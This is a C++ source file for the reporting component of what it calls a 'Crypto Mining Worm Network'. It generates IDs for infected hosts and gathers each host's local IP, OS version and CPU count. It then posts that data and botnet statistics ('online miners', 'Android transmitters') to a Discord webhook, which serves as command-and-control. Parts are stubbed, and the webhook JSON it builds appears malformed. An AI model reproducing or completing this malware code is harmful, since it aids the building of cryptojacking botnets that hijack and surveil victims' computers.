#include "discord_connector.h"
#include <iostream>
#include <thread>
#include <chrono>
#include <windows.h>
#include <wininet.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iphlpapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string>
#include <ctime>
#include <random>
#include <sstream>
#include <iomanip>
#include "logger.h"

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "iphlpapi.lib")

DiscordConnector::DiscordConnector(const std::string& botToken, const std::string& webhookUrl) 
    : botToken(botToken), webhookUrl(webhookUrl), connected(false), updateInterval(30), lastUpdate(0) {
    Logger logger;
    logger.log("Initializing Discord Connector...");
}

DiscordConnector::~DiscordConnector() {
    disconnectFromBot();
}

void DiscordConnector::registerWorm(const WormInfo& worm) {
    Logger logger;
    logger.log("Registering worm: " + worm.id);
    
    registeredWorms[worm.id] = worm;
    sendInformationToBot();
}

void DiscordConnector::updateWormStatus(const std::string& wormId, const std::string& status) {
    Logger logger;
    logger.log("Updating worm status: " + wormId + " -> " + status);
    
    if (registeredWorms.find(wormId) != registeredWorms.end()) {
        registeredWorms[wormId].status = status;
        registeredWorms[wormId].lastSeen = getCurrentTime();
        sendInformationToBot();
    }
}

void DiscordConnector::unregisterWorm(const std::string& wormId) {
    Logger logger;
    logger.log("Unregistering worm: " + wormId);
    
    registeredWorms.erase(wormId);
    sendInformationToBot();
}

void DiscordConnector::gatherSystemInfo() {
    Logger logger;
    logger.log("Gathering system information...");

    WormInfo currentWorm;
    currentWorm.id = generateWormId();
    currentWorm.type = isAndroidEnvironment() ? "android" : "windows";
    currentWorm.status = "online";
    currentWorm.lastSeen = getCurrentTime();
    currentWorm.ipAddress = getLocalIPAddress();
    currentWorm.osVersion = getOSVersion();
    currentWorm.cpuInfo = getCPUInfo();

    registerWorm(currentWorm);
}

void DiscordConnector::sendInformationToBot() {
    if (!isConnected()) {
        connectToBot();
    }

    // Create payload with worm information
    std::string payload = createWebhookPayload();
    
    // Send to Discord webhook
    if (sendHttpRequest(webhookUrl, payload, "application/json")) {
        Logger logger;
        logger.log("Information sent to Discord successfully");
    } else {
        Logger logger;
        logger.log("Failed to send information to Discord");
    }
}

void DiscordConnector::updateWebhook() {
    std::time_t now = std::time(nullptr);
    
    // Check if it's time to update
    if (now - lastUpdate >= updateInterval) {
        Logger logger;
        logger.log("Updating Discord webhook...");
        
        sendInformationToBot();
        lastUpdate = now;
    }
}

bool DiscordConnector::connectToBot() {
    Logger logger;
    logger.log("Connecting to Discord bot...");
    
    // Simulate connection to Discord bot
    // In a real implementation, this would establish a WebSocket connection
    connected = true;
    
    logger.log("Connected to Discord bot successfully");
    return true;
}

void DiscordConnector::disconnectFromBot() {
    if (connected) {
        Logger logger;
        logger.log("Disconnecting from Discord bot...");
        
        connected = false;
        logger.log("Disconnected from Discord bot");
    }
}

bool DiscordConnector::isConnected() const {
    return connected;
}

void DiscordConnector::setUpdateInterval(int seconds) {
    updateInterval = seconds;
    Logger logger;
    logger.log("Update interval set to: " + std::to_string(seconds) + " seconds");
}

void DiscordConnector::setWebhookUrl(const std::string& url) {
    webhookUrl = url;
    Logger logger;
    logger.log("Webhook URL updated: " + url);
}

std::string DiscordConnector::generateWormId() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 15);
    const char hex[] = "0123456789ABCDEF";
    
    std::string id = "WORM-";
    for (int i = 0; i < 12; ++i) {
        id += hex[dis(gen)];
    }
    
    return id;
}

std::string DiscordConnector::getCurrentTime() {
    std::time_t now = std::time(nullptr);
    std::tm* localTime = std::localtime(&now);
    
    std::ostringstream oss;
    oss << std::put_time(localTime, "%Y-%m-%d %H:%M:%S");
    
    return oss.str();
}

std::string DiscordConnector::getSystemInfo() {
    std::ostringstream info;
    info << "System Type: " << (isAndroidEnvironment() ? "Android" : "Windows") << std::endl;
    info << "IP Address: " << getLocalIPAddress() << std::endl;
    info << "OS Version: " << getOSVersion() << std::endl;
    info << "CPU Info: " << getCPUInfo() << std::endl;
    
    return info.str();
}

std::string DiscordConnector::getLocalIPAddress() {
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    
    struct hostent* host = gethostbyname(hostname);
    if (host != nullptr) {
        struct in_addr addr;
        memcpy(&addr, host->h_addr_list[0], sizeof(in_addr));
        return inet_ntoa(addr);
    }
    
    return "Unknown";
}

std::string DiscordConnector::getOSVersion() {
    OSVERSIONINFO osvi;
    ZeroMemory(&osvi, sizeof(OSVERSIONINFO));
    osvi.dwOSVersionInfoSize = sizeof(OSVERSIONINFO);
    
    if (GetVersionEx(&osvi)) {
        std::ostringstream oss;
        oss << osvi.dwMajorVersion << "." << osvi.dwMinorVersion << "." << osvi.dwBuildNumber;
        return oss.str();
    }
    
    return "Unknown";
}

std::string DiscordConnector::getCPUInfo() {
    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    
    std::ostringstream oss;
    oss << "Cores: " << sysInfo.dwNumberOfProcessors;
    
    return oss.str();
}

bool DiscordConnector::sendHttpRequest(const std::string& url, const std::string& data, const std::string& contentType) {
    Logger logger;
    logger.log("Sending HTTP request to: " + url);
    
    HINTERNET hInternet = InternetOpenA("DiscordConnector", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hInternet) {
        logger.log("InternetOpen failed");
        return false;
    }
    
    // Extract hostname from URL
    std::string hostname = "discord.com";
    size_t protocolEnd = url.find("://");
    if (protocolEnd != std::string::npos) {
        size_t pathStart = url.find("/", protocolEnd + 3);
        if (pathStart != std::string::npos) {
            hostname = url.substr(protocolEnd + 3, pathStart - protocolEnd - 3);
        }
    }
    
    HINTERNET hConnect = InternetConnectA(hInternet, hostname.c_str(), INTERNET_DEFAULT_HTTPS_PORT, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 1);
    if (!hConnect) {
        logger.log("InternetConnect failed");
        InternetCloseHandle(hInternet);
        return false;
    }
    
    // Extract path from URL
    std::string path = "/api/webhooks/" + webhookUrl.substr(webhookUrl.find_last_of("/") + 1);
    HINTERNET hRequest = HttpOpenRequestA(hConnect, "POST", path.c_str(), NULL, NULL, NULL,
                                         INTERNET_FLAG_SECURE | INTERNET_FLAG_RELOAD, 1);
    if (!hRequest) {
        logger.log("HttpOpenRequest failed");
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
        return false;
    }
    
    // Set headers
    std::string userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) WormBot/1.0";
    std::string accept = "application/json";
    std::string authorization = "Bot " + botToken;
    
    HttpAddRequestHeadersA(hRequest, ("User-Agent: " + userAgent).c_str(), -1, HTTP_ADDREQ_FLAG_ADD);
    HttpAddRequestHeadersA(hRequest, ("Accept: " + accept).c_str(), -1, HTTP_ADDREQ_FLAG_ADD);
    HttpAddRequestHeadersA(hRequest, ("Authorization: " + authorization).c_str(), -1, HTTP_ADDREQ_FLAG_ADD);
    HttpAddRequestHeadersA(hRequest, ("Content-Type: " + contentType).c_str(), -1, HTTP_ADDREQ_FLAG_ADD);
    
    // Send request
    if (!HttpSendRequestA(hRequest, NULL, 0, (LPVOID)data.c_str(), data.length())) {
        logger.log("HttpSendRequest failed");
        InternetCloseHandle(hRequest);
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
        return false;
    }
    
    // Get response
    DWORD statusCode = 0;
    DWORD statusCodeSize = sizeof(statusCode);
    if (HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE, &statusCode, &statusCodeSize, NULL)) {
        logger.log("HTTP Response Code: " + std::to_string(statusCode));
    } else {
        logger.log("Failed to get HTTP response code");
    }
    
    bool success = (statusCode == 200 || statusCode == 204);
    
    InternetCloseHandle(hRequest);
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hInternet);
    
    return success;
}

std::string DiscordConnector::createWebhookPayload() {
    // Count worm statistics
    int totalWorms = registeredWorms.size();
    int onlineMiners = 0;
    int offlineMiners = 0;
    int androidTransmitters = 0;
    int windowsMiners = 0;
    
    for (const auto& pair : registeredWorms) {
        const WormInfo& worm = pair.second;
        if (worm.status == "online") {
            onlineMiners++;
        } else {
            offlineMiners++;
        }
        
        if (worm.type == "android") {
            androidTransmitters++;
        } else {
            windowsMiners++;
        }
    }
    
    // Create Discord embed
    std::string embed = R"({
        "embeds": [{
            "title": "🐍 Crypto Mining Worm Network Status",
            "color": 5814783,
            "fields": [
                {
                    "name": "📊 Network Statistics",
                    "value": "**Total Worms:** )" + std::to_string(totalWorms) + R"(**\n" +
                             "**Online Miners:** )" + std::to_string(onlineMiners) + R"(**\n" +
                             "**Offline Miners:** )" + std::to_string(offlineMiners) + R"(**\n" +
                             "**Android Transmitters:** )" + std::to_string(androidTransmitters) + R"(**\n" +
                             "**Windows Miners:** )" + std::to_string(windowsMiners) + R"(**",
                    "inline": true
                },
                {
                    "name": "🔍 Active Worms",
                    "value": ")";
    
    // Add list of active worms
    for (const auto& pair : registeredWorms) {
        const WormInfo& worm = pair.second;
        if (worm.status == "online") {
            embed += "\n• **" + worm.id + "** (" + worm.type + ")";
        }
    }
    
    if (onlineMiners == 0) {
        embed += "No active worms";
    }
    
    embed += R"(",
                    "inline": true
                },
                {
                    "name": "⚙️ System Information",
                    "value": "Last Update: )" + getCurrentTime() + R"("\n" +
                             "Update Interval: )" + std::to_string(updateInterval) + R"( seconds\n" +
                             "Bot Status: )" + (connected ? "Connected" : "Disconnected") + R"(",
                    "inline": false
                }
            ],
            "footer": {
                "text": "Crypto Mining Worm Network Monitor | Auto-updating every )" + std::to_string(updateInterval) + R"( seconds"
            },
            "timestamp": ")" + getCurrentTime() + R"("
        }]
    })";
    
    return embed;
}

// Function to check if running on Android
bool isAndroidEnvironment() {
    // This would be implemented differently for actual Android compilation
    // For Windows version, return false
    return false;
}